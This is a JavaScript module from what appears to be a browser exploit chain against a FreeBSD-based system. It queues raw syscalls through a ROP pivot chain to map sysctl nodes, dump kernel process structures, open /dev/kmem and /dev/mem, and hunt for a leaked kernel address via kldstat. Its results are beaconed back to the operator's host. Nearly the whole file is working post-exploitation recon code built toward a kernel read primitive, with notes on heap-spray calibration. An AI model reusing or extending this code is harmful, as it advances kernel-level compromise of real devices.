//#region Kernel Recon — batched syscall-surface experiment (read-only)
// Injection contract: boot.js dynamically re-loads src/poc/payload.js inside
// arw_main, and payload.js's poc_run re-declares poc_run — any wrapper here
// would be clobbered. So payload.js's own poc_run calls krecon_build_requests()
// (defined below; main.js loads this file before boot.js loads payload.js)
// and appends the recon syscalls to the pivot-pass ROP chain. boot.js then
// executes calls = [getpid] + [notify, ...recon] and stores each call's rax
// at RESULT_OFF + i*8. KRECON_METAS[i] describes calls[i] 1:1:
// [pid, skip(notify), ...recon].
// recon_report() runs post-verdict and reads stage memory only — zero native
// machinery, so the report cannot fault the chain.
// Read-only discipline: sysctl probes/reads, getuid/sandbox, O_RDONLY opens
// that are never read from. A bad pointer or missing node returns errno,
// never a crash.
// Beacon tags: KRECON-REPORT / KRECON-DONE, flushed per group.

const KRECON_TOPLEVEL = 32; // sysctl top-level nodes mapped
const KRECON_KERNSUB = 32; // CTL_KERN second-level nodes mapped
const KRECON_PROCSUB = 24; // KERN_PROC subnodes mapped against pid 0

const KRECON_REQUESTS = [];
const KRECON_METAS = [];

// Batch plan: edited HERE per run (host-side), never fetched at runtime —
// one extra XHR before the spray shifts the calibration by one allocation.
// leak1 = Tier-1 probes only; leak2/leak3 = min-content + one mib sweep;
// full = the whole regression set.
const KRECON_PLAN_DEFAULT = 'leak1a';

function krecon_ename(errno) {
  const names = { 1: 'EPERM', 2: 'ENOENT', 9: 'EBADF', 12: 'ENOMEM', 13: 'EACCES', 14: 'EFAULT', 22: 'EINVAL', 34: 'ERANGE', 78: 'ENOSYS' };
  return names[errno] || 'e' + errno;
}

function krecon_mib(values) {
  const mib = malloc(values.length * 4);
  for (let i = 0; i < values.length; i++) write32(mib + i * 4, values[i]);
  return mib;
}

function krecon_req(rax, args, meta) {
  KRECON_REQUESTS.push({ rax: rax, address: native_context.targets.syscall_wrapper, args: args });
  KRECON_METAS.push(meta);
}

// Existence/size probe: old=NULL with a real oldlenp slot the kernel fills.
function krecon_probe(mib_values, name, meta_extra) {
  const mib = krecon_mib(mib_values);
  const size = malloc(8);
  const meta = { kind: 'probe', name: name, size: size, mib: mib_values };
  if (meta_extra) for (const key in meta_extra) meta[key] = meta_extra[key];
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, 0, size, 0, 0], meta);
}

// Node read with a preallocated buffer wired to oldlenp at build time.
function krecon_read(mib_values, buf_size, meta) {
  const mib = krecon_mib(mib_values);
  const buf = malloc(buf_size);
  const size = malloc(8);
  write64(size, buf_size);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, buf, size, 0, 0], {
    kind: meta.kind,
    name: meta.name,
    buf: buf,
    len: buf_size,
  });
}

function krecon_string_arg(text) {
  const bytes = new TextEncoder().encode(String(text));
  const buf = malloc(bytes.length + 1);
  const offset = buf - native_context.stage.backing;
  for (let i = 0; i < bytes.length; i++) stage_view.setUint8(offset + i, bytes[i]);
  stage_view.setUint8(offset + bytes.length, 0);
  return { buf: buf, len: bytes.length };
}

//#region plan builder — runs at pivot-pass time inside healthy machinery
// Called by payload.js's poc_run. Returns the recon requests to append after
// the notify. Metas: [pid, skip(notify), ...recon] matching calls =
// [getpid, notify, ...recon].
function krecon_build_requests() {
  KRECON_REQUESTS.length = 0;
  KRECON_METAS.length = 0;

  // index 0 = boot.js getpid, index 1 = the notify request (payload.js)
  KRECON_METAS.push({ kind: 'val', name: 'pid' });
  KRECON_METAS.push({ kind: 'skip', name: 'notify' });

  // host-controlled batch plan (see /zeta/plan.json): the chain's heap layout
  // is calibrated around a batch of ~108 calls; oversized batches break the
  // spray (THENABLE_STAGE_BOUNDS). leak1 = Tier-1 probes only (~6 calls,
  // closest to pristine); leak2/leak3 = minimal content set + one mib sweep.
  const mode = window.KRECON_PLAN || KRECON_PLAN_DEFAULT;
  beacon('KRECON-PLAN', 'mode=' + mode);
  if (mode === 'leak1') {
    leak_plan_tier1();
    return KRECON_REQUESTS;
  }
  if (mode === 'leak1a') {
    leak_plan_boring(); // kldnext + cpuset + rtprio only — no kldstat
    return KRECON_REQUESTS;
  }
  if (mode === 'leak1b') {
    leak_plan_kldstat(); // the exotic probe alone — hang suspect #1
    return KRECON_REQUESTS;
  }
  if (mode === 'leak2') {
    krecon_min();
    leak_plan_mib(6, 31, 'hw');
    return KRECON_REQUESTS;
  }
  if (mode === 'leak3') {
    krecon_min();
    leak_plan_mib(4, 41, 'net');
    return KRECON_REQUESTS;
  }

  // identity
  krecon_req(SYSCALL.getuid, [], { kind: 'val', name: 'uid' });
  krecon_req(SYSCALL.is_in_sandbox, [], { kind: 'val', name: 'sandbox' });

  // firmware via kern.sdk_version: translate then read, in one chain —
  // the translate writes the 2-word MIB the read consumes right after.
  const fw_name = krecon_string_arg('kern.sdk_version');
  const fw_mib = malloc(8);
  const fw_xlen = malloc(8);
  write64(fw_xlen, 0x70);
  krecon_req(SYSCALL.sysctl, [0x300000000, 2, fw_mib, fw_xlen, fw_name.buf, fw_name.len], { kind: 'skip', name: 'fw-translate' });
  const fw_buf = malloc(8);
  const fw_len = malloc(8);
  write64(fw_len, 8);
  krecon_req(SYSCALL.sysctl, [fw_mib, 2, fw_buf, fw_len, 0, 0], { kind: 'fw', name: 'fw', buf: fw_buf, len: 8 });

  // kernel memory strings — the build string is FW-verification evidence
  krecon_read([1, 1], 0x80, { kind: 'text', name: 'ostype' });
  krecon_read([1, 2], 0x80, { kind: 'text', name: 'osrelease' });
  krecon_read([1, 4], 0x200, { kind: 'text', name: 'version' });
  krecon_read([1, 3], 8, { kind: 'u32', name: 'osrevision' });
  krecon_read([1, 21], 16, { kind: 'hex', name: 'boottime' });

  // top-level sysctl map
  for (let node = 0; node < KRECON_TOPLEVEL; node++) krecon_probe([node], 'top' + node);

  // CTL_KERN second-level map
  for (let k = 1; k <= KRECON_KERNSUB; k++) krecon_probe([1, k], 'kern' + k);

  // KERN_PROC subnode map against pid 0 (swapper exists every boot)
  for (let x = 0; x < KRECON_PROCSUB; x++) krecon_probe([1, 14, x, 0], 'proc' + x);

  // KERN_PROC_ALL: real kernel proc-structure read if retail allows it
  krecon_read([1, 14, 0], 0x1000, { kind: 'hex', name: 'procall' });

  // swapper kinfo_proc: raw struct layout reference
  krecon_read([1, 14, 1, 0], 0x600, { kind: 'hex', name: 'kinfo0' });

  // v5: the one permitted KERN_PROC node found live (proc8, sz6576 for pid 0)
  // full-buffer sparse dump: every nonzero qword beaconed as off=val
  krecon_read([1, 14, 8, 0], 0x1a00, { kind: 'sparse', name: 'proc8' });
  // v4: values of the other permitted kern nodes found live (sz1, sz4, sz4)
  krecon_read([1, 10], 8, { kind: 'hex', name: 'kern10' });
  krecon_read([1, 20], 8, { kind: 'hex', name: 'kern20' });
  krecon_read([1, 24], 8, { kind: 'hex', name: 'kern24' });

  // kernel-interesting device nodes: open only, never read, fd stays open
  for (const dev of ['/dev/klog', '/dev/kmem', '/dev/mem']) {
    const path = krecon_string_arg(dev);
    krecon_req(SYSCALL.open, [path.buf, O_RDONLY, 0], { kind: 'val', name: 'open:' + dev });
  }

  leak_plan_tier1();
  leak_plan_mib(6, 31, 'hw');
  leak_plan_mib(4, 41, 'net');
  return KRECON_REQUESTS;
}

//#region leak sweep — Track A Tier 1 (see docs/LEAK-SWEEP-MATRIX.md)
// Mission: find a call that writes a kernel VA into a user buffer. Per-probe
// beacon = LEAK-PROBE {id, call, args_summary, ret, errno, buf_cksum,
// pointer_qwords}. Buffers live in the stage heap, never in beacons.
// A candidate is flagged CONFIRMED-CANDIDATE on a kernel-range VA; full
// CONFIRMED (two independent probes + sentinel read at that VA) waits for a
// kernel read primitive.

const KLDSTAT_BUF = 0x420;
const LEAK_ALLOC = (size) => malloc(size);

function leak_flagged_qwords(buf, length) {
  const offset = buf - native_context.stage.backing;
  const found = [];
  for (let off = 0; off + 8 <= length && found.length < 8; off += 8) {
    const high = stage_view.getUint32(offset + off + 4, true);
    const low = stage_view.getUint32(offset + off, true);
    if (high === 0 && low === 0) continue;
    if (high === 0xffffffff || (high >= 0x7 && high <= 0x9 && low >= 0x100000)) {
      found.push('+0x' + off.toString(16) + '=0x' + high.toString(16).padStart(8, '0') + low.toString(16).padStart(8, '0'));
    }
  }
  return found;
}

function leak_buf_cksum(buf, length) {
  // fletcher-32 over the buffer (post-verdict DataView read; sha256 is done
  // host-side on exfil paths instead — noted in the matrix doc)
  const offset = buf - native_context.stage.backing;
  let sum1 = 0xffff;
  let sum2 = 0xffff;
  for (let i = 0; i < length; i++) {
    sum1 = (sum1 + stage_view.getUint8(offset + i)) % 0xffff;
    sum2 = (sum2 + sum1) % 0xffff;
  }
  return (sum2 << 16) | sum1;
}

// minimal content regression for the leak2/leak3 plans: kernel-memory
// strings + fw, 8 calls, keeps the boot-string verification alive per run
function krecon_min() {
  const fw_name = krecon_string_arg('kern.sdk_version');
  const fw_mib = malloc(8);
  const fw_xlen = malloc(8);
  write64(fw_xlen, 0x70);
  krecon_req(SYSCALL.sysctl, [0x300000000, 2, fw_mib, fw_xlen, fw_name.buf, fw_name.len], { kind: 'skip', name: 'fw-translate' });
  const fw_buf = malloc(8);
  const fw_len = malloc(8);
  write64(fw_len, 8);
  krecon_req(SYSCALL.sysctl, [fw_mib, 2, fw_buf, fw_len, 0, 0], { kind: 'fw', name: 'fw', buf: fw_buf, len: 8 });
  krecon_read([1, 1], 0x80, { kind: 'text', name: 'ostype' });
  krecon_read([1, 2], 0x80, { kind: 'text', name: 'osrelease' });
  krecon_read([1, 4], 0x200, { kind: 'text', name: 'version' });
  krecon_read([1, 3], 8, { kind: 'u32', name: 'osrevision' });
  krecon_read([1, 21], 16, { kind: 'hex', name: 'boottime' });
}

// A3 mib taxonomy sweep for one top-level tree
function leak_plan_mib(top, count, prefix) {
  for (let k = 0; k < count; k++) krecon_probe([top, k], prefix + k, { leak: true, id: 'A3', call: 'sysctl [' + top + ',' + k + ']', args_summary: 'old=NULL,oldlenp=slot' });
}

// Tier 1: direct VA exposure probes (kldstat + the boring three)
function leak_plan_tier1() {
  leak_plan_kldstat();
  leak_plan_boring();
}

// A1a: kldstat(-1, stat) with stat.name = "kernel". FreeBSD kldstat(2)
// resolves by name when id = -1; stat.address = kernel load VA if the call
// is permitted on retail. FreeBSD amd64 kldstat = 148 (0x94).
// HANG SUSPECT #1 (21:14 run: pivot never returned after pass-2 trigger) —
// bisection plans leak1a (without) / leak1b (alone) isolate it.
function leak_plan_kldstat() {
  const stat = LEAK_ALLOC(KLDSTAT_BUF);
  const stat_off = stat - native_context.stage.backing;
  stage_view.setUint32(stat_off, 1, true); // stat.version = 1
  const kname = new TextEncoder().encode('kernel');
  for (let i = 0; i < kname.length; i++) stage_view.setUint8(stat_off + 8 + i, kname[i]);
  stage_view.setUint8(stat_off + 8 + kname.length, 0);
  krecon_req(0x94, [-1, stat], {
    kind: 'kldstat', name: 'kldstat-kernel', buf: stat, len: KLDSTAT_BUF,
    leak: true, id: 'A1a', call: 'kldstat(-1, &stat{version=1,name="kernel"})',
    args_summary: 'id=-1,stat@stage',
  });
}

// the three boring Tier-1 probes (kldnext + cpuset + rtprio)
function leak_plan_boring() {
  // A1b: kldnext(0) -> first module id (or EPERM). FreeBSD amd64 = 146.
  krecon_req(0x92, [0], {
    kind: 'val', name: 'kldnext0',
    leak: true, id: 'A1b', call: 'kldnext(0)', args_summary: 'id=0',
  });

  // A6: cpuset_getaffinity — syscall 0x1e7 is in the chain's SYSCALL table.
  const mask = LEAK_ALLOC(0x100);
  krecon_req(SYSCALL.cpuset_getaffinity, [3, 1, -1, 0x100, mask], {
    kind: 'sparse', name: 'cpuset', buf: mask, len: 0x100,
    leak: true, id: 'A6', call: 'cpuset_getaffinity(3,1,-1,0x100,&mask)',
    args_summary: 'level=3,which=1,id=-1',
  });

  // A14: rtprio_thread(RTP_LOOKUP=0, 0, &rtprio) — syscall 0x1d2 in table.
  const rtp = LEAK_ALLOC(0x10);
  krecon_req(SYSCALL.rtprio_thread, [0, 0, rtp], {
    kind: 'sparse', name: 'rtprio', buf: rtp, len: 0x10,
    leak: true, id: 'A14', call: 'rtprio_thread(0,0,&rtprio)',
    args_summary: 'function=RTP_LOOKUP,pid=0',
  });

}
//#endregion
//#endregion

//#region report — post-verdict, stage-DataView only, zero native machinery
function krecon_stage_hex(buf, length) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < length; i++) {
    out += stage_view.getUint8(offset + i).toString(16).padStart(2, '0');
    if (i % 4 === 3) out += ' ';
  }
  return out.trimEnd();
}

function krecon_stage_string(buf, limit) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < limit; i++) {
    const byte = stage_view.getUint8(offset + i);
    if (!byte) break;
    out += String.fromCharCode(byte);
  }
  return out;
}

function krecon_stage_u32(buf, plus) {
  return stage_view.getUint32(buf - native_context.stage.backing + (plus || 0), true);
}

function krecon_probe_size(slot) {
  const offset = slot - native_context.stage.backing;
  return BigInt(stage_view.getUint32(offset, true)) | (BigInt(stage_view.getUint32(offset + 4, true)) << 32n);
}

function krecon_result(index) {
  const low = stage_view.getUint32(RESULT_OFF + index * 8, true);
  const high = stage_view.getUint32(RESULT_OFF + index * 8 + 4, true);
  if (low === CHAIN_SENTINEL_LO && high === CHAIN_SENTINEL_HI) return null;
  return BigInt.asIntN(64, (BigInt(high) << 32n) | BigInt(low));
}

function recon_report() {
  const group = [];
  let pid = 'unknown';

  const flush = () => {
    if (!group.length) return;
    beacon('KRECON-REPORT', group.join('|'));
    flush_beacons();
    group.length = 0;
  };

  for (let i = 0; i < KRECON_METAS.length; i++) {
    const meta = KRECON_METAS[i];
    const result = krecon_result(i);
    if (meta.kind === 'skip') continue;

    if (result === null) {
      if (meta.leak) {
        beacon('LEAK-PROBE', JSON.stringify({ id: meta.id, call: meta.call, args_summary: meta.args_summary, ret: 'NOTEXEC', errno: 0, buf_cksum: '0', pointer_qwords: [] }));
        flush_beacons();
      }
      group.push(meta.name + '=NOTEXEC');
      continue;
    }
    const signed = Number(result);
    const err = signed < 0 ? 'errno=' + -signed + '(' + krecon_ename(-signed) + ')' : null;
    const okval = '0x' + result.toString(16);

    if (meta.kind === 'val') {
      if (meta.name === 'pid') {
        pid = String(signed);
        group.push('pid=' + pid);
      } else {
        group.push(meta.name + '=' + (err || okval));
      }
      if (meta.leak) {
        beacon('LEAK-PROBE', JSON.stringify({ id: meta.id, call: meta.call, args_summary: meta.args_summary, ret: err || okval, errno: signed < 0 ? -signed : 0, buf_cksum: '0', pointer_qwords: [] }));
        flush_beacons();
      }
      if (group.length >= 8) flush();
    } else if (meta.kind === 'probe') {
      if (signed < 0) group.push(meta.name + '=' + err);
      else {
        const size = Number(krecon_probe_size(meta.size));
        group.push(meta.name + '=ok' + (size ? ':sz' + size : ''));
      }
      if (meta.leak) {
        beacon('LEAK-PROBE', JSON.stringify({ id: 'A3', call: 'sysctl mib ' + meta.mib.join(','), args_summary: 'probe old=NULL', ret: signed < 0 ? err : 'ok', errno: signed < 0 ? -signed : 0, buf_cksum: '0', pointer_qwords: [] }));
        flush_beacons();
      }
      if (group.length >= 10) flush();
    } else if (meta.kind === 'text') {
      group.push(meta.name + '=' + (err || krecon_stage_string(meta.buf, 240).slice(0, 240)));
      if (meta.name === 'version') flush();
      else if (group.length >= 4) flush();
    } else if (meta.kind === 'kldstat') {
      // struct kld_file_stat: address (caddr_t) at +0x410 on amd64
      if (signed < 0) {
        group.push(meta.name + '=' + err);
      } else {
        const addr_offset = meta.buf - native_context.stage.backing + 0x410;
        const address = BigInt(stage_view.getUint32(addr_offset + 4, true)) | (BigInt(stage_view.getUint32(addr_offset, true)) << 32n);
        const pointer_qwords = leak_flagged_qwords(meta.buf, meta.len);
        group.push(meta.name + '=addr=0x' + address.toString(16) + (pointer_qwords.length ? ' PTR[' + pointer_qwords.join(',') + ']' : ''));
        beacon('LEAK-PROBE', JSON.stringify({
          id: meta.id, call: meta.call, args_summary: meta.args_summary,
          ret: '0x' + result.toString(16), errno: 0,
          buf_cksum: '0x' + leak_buf_cksum(meta.buf, meta.len).toString(16),
          pointer_qwords: pointer_qwords,
          address: '0x' + address.toString(16),
        }));
        if (address >= 0xffffffff80000000n && address < 0xfffffff000000000n) {
          beacon('DUMP-BASE-CANDIDATE', 'source=kldstat|address=0x' + address.toString(16) + '|status=CONFIRMED-CANDIDATE|confirmation=awaits-kernel-read-primitive');
        }
      }
      flush_beacons();
    } else if (meta.kind === 'u32') {
      group.push(meta.name + '=' + (err || String(krecon_stage_u32(meta.buf, 0))));
    } else if (meta.kind === 'fw') {
      if (err) {
        group.push('fw=' + err);
      } else {
        const raw = krecon_stage_u32(meta.buf, 0);
        const bcd = (x) => (x >> 4) * 10 + (x & 0x0f);
        group.push('fw=' + bcd((raw >> 24) & 0xff) + '.' + String(bcd((raw >> 16) & 0xff)).padStart(2, '0'));
      }
    } else if (meta.kind === 'sparse') {
      if (signed < 0) {
        group.push(meta.name + '=' + err);
      } else {
        // stream every nonzero qword of the buffer as +off=0xval chunks
        const offset = meta.buf - native_context.stage.backing;
        let words = 0;
        let chunk = [];
        for (let off = 0; off < meta.len; off += 8) {
          const lo = stage_view.getUint32(offset + off, true);
          const hi = stage_view.getUint32(offset + off + 4, true);
          if (lo === 0 && hi === 0) continue;
          words++;
          chunk.push('+' + off.toString(16) + '=0x' + hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'));
          if (chunk.length >= 16) {
            beacon('KRECON-SPARSE', meta.name + ' ' + chunk.join('|'));
            flush_beacons();
            chunk.length = 0;
          }
        }
        if (chunk.length) {
          beacon('KRECON-SPARSE', meta.name + ' ' + chunk.join('|'));
          flush_beacons();
        }
        group.push(meta.name + '=sparse words=' + words);
      }
      flush();
    } else if (meta.kind === 'hex') {
      const length = Math.min(meta.len, meta.name === 'kinfo0' ? 96 : 64);
      group.push(meta.name + '=' + (err || krecon_stage_hex(meta.buf, length)));
      flush();
    }
  }
  flush();
  beacon('KRECON-DONE', 'requests=' + KRECON_METAS.length + '|pid=' + pid);
  flush_beacons();
}
//#endregion
